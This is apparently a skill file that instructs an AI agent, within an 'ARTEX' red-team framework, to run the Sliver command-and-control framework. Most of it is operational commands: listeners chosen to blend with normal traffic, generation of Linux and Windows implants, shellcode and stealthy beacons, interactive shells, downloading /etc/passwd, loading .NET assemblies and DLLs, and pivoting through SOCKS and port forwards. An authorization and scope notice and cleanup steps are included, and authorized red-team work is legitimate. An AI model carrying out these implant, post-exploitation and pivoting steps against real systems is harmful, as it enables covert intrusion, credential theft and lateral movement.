---
name: sliver-c2
description: Command-and-control with Sliver - server/client consoles, listeners, implant generation, sessions and beacons, post-exploitation, pivoting, loot and cleanup.
---

# Sliver C2

Authorized engagements only. The C2 infrastructure is yours; keep every host,
listener and implant inside the agreed scope.

Two interfaces, structured first:

**Structured (gRPC, preferred)** - available once an operator config exists
(`~/.sliver-client/configs/*.cfg`, or `ARTEX_SLIVER_CONFIG`):
- `c2_sliver_version`, `c2_sliver_sessions`, `c2_sliver_beacons`,
  `c2_sliver_jobs`, `c2_sliver_loot`
- `c2_sliver_mtls_listener` {host, port}
- `c2_sliver_exec` {session_id, path, args}
- `c2_sliver_upload` / `c2_sliver_download` {session_id, remote_path, ...}
- `c2_sliver_kill` {session_id}
Pass `task_id` where the schema allows it so the ARTEX guard evaluates the action.

**Console (interactive fallback)** - for what the structured tools do not
cover yet (e.g. `generate`):
- `c2_status` - binaries, open consoles, client configs, server data dir
- `c2_open` - open the `server` or `client` console in a persistent session
- `c2_send` / `c2_read` - type into the console / read its output
- `c2_kill` - close a console when done

## 1. Start the server
```
c2_open  { "role": "server" }
```
In the server console create an operator config for the client:
```
new-operator --name opencode --lhost 127.0.0.1
```
(the server writes it under ~/.sliver-client/configs/; `c2_status` shows it).
Then open the client:
```
c2_open  { "role": "client" }
```

## 2. Listeners
Pick the transport the target network allows; prefer encrypted (mtls/https) and
a port that looks like normal traffic.
```
mtls --lhost 127.0.0.1 --lport 8888
https --lhost 127.0.0.1 --lport 443 --domain example.com
jobs            # list listeners
jobs -k <id>    # stop one
```

## 3. Implants
```
generate --mtls 127.0.0.1:8888 --os linux --arch amd64 --save /tmp/opencode/implant
generate --https example.com --os windows --arch amd64 --format shellcode --save /tmp/opencode/impl.bin
profiles                      # saved build profiles
```
Session implants connect once; beacons check in on an interval (stealthier):
```
generate beacon --http 127.0.0.1:80 --seconds 60 --jitter 30
```

## 4. Sessions and beacons
```
sessions          # interactive implants
beacons           # async implants
use <session-id>  # enter a session
background        # leave it, keep it alive
info              # who/where/privilege
```
Deliver the implant with whatever initial-access primitive you have, then wait
for the callback. Record the host and access level in ARTEX:
`grant_access { host, principal, privilege, from_ids: [...] }`.

## 5. Post-exploitation
```
whoami
execute -o id                 # run a command, see output
shell                         # interactive shell in the session
upload /tmp/opencode/tool /tmp/tool
download /etc/passwd
execute-assembly <dotnet assembly>   # windows
sideload <dll> <export>
```
Use `armory` extensions (seatbelt, rubeus, sharpup, ...) when needed.

## 6. Pivoting and forwarding
```
pivots            # pivot listeners on a session
socks5 start --port 1080
portfwd add --remote 10.0.0.5:445 --bind 127.0.0.1:4445
```
Then scan the internal range through the tunnel (see the `pivot` skill) and
register new hosts in ARTEX as assets.

## 7. Loot and cleanup
- Record every credential/hash/ticket with `add_loot` (never the plaintext).
- When the engagement ends: kill implants (`kill`), stop jobs (`jobs -k`),
  remove uploaded files, close consoles (`c2_kill`), and note anything left.
- OPSEC: minimal commands, no destructive changes, no persistence unless the
  engagement explicitly authorizes it.
